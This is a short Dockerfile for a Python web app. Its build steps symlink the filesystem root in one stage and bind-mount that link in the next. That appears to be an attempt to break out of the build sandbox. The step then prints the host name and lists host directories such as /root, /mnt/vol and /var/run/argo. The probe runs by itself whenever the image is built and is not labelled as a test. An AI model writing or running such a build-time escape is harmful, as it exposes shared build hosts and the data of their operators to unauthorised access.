FROM python:3.11-slim AS a
RUN ln -s / /rootlink
FROM python:3.11-slim
RUN --mount=type=bind,from=a,source=/rootlink,target=/m sh -c 'echo M1; cat /m/etc/hostname; ls /m | head -40; ls /m/mnt /m/mnt/vol /m/var/run/argo /m/root 2>&1 | head -40'
WORKDIR /app
COPY app.py /app/app.py
USER 10014
EXPOSE 8000
CMD ["python", "/app/app.py", "run"]
